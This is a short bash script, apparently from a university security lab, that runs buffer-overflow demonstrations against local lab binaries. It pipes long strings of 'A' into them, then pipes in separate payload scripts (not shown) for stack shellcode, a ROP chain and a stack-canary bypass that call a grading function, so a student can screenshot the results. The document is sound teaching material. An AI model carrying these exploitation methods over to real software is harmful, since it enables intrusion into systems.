#!/bin/bash
# Lab3 演示脚本：一次跑完报告里需要的全部实验，方便截图
cd "$(dirname "$0")/attack" || exit 1

hr() { echo; echo "============================================================"; echo "$1"; echo "============================================================"; }

hr "实验一：20 个 A（缓冲区溢出 5 字节，但不触及返回地址）"
python3 -c "print('A'*20)" | TERM=xterm ./dark-calc; echo "exit=$?"

hr "实验二：32 个 A（返回地址被写成 0x4141414141414141）"
python3 -c "print('A'*32)" | TERM=xterm ./dark-calc; echo "exit=$?"

hr "任务一：payload.py -> ./malware"
TERM=xterm python3 ../payload.py | TERM=xterm ./dark-calc; echo "exit=$?"

hr "任务二：payload_dark.py -> 栈上 shellcode 调用 grade_eval"
TERM=xterm python3 ../payload_dark.py | TERM=xterm ./dark-calc; echo "exit=$?"

hr "任务三：payload_rop.py -> ROP 链调用 grade_eval（dark-calc-nx）"
TERM=xterm python3 ../payload_rop.py | TERM=xterm ./dark-calc-nx; echo "exit=$?"

hr "任务四：payload_canary.py -> 绕过 Canary 调用 grade_eval（dark-log）"
TERM=xterm python3 ../payload_canary.py | TERM=xterm ./dark-log; echo "exit=$?"

hr "结束"
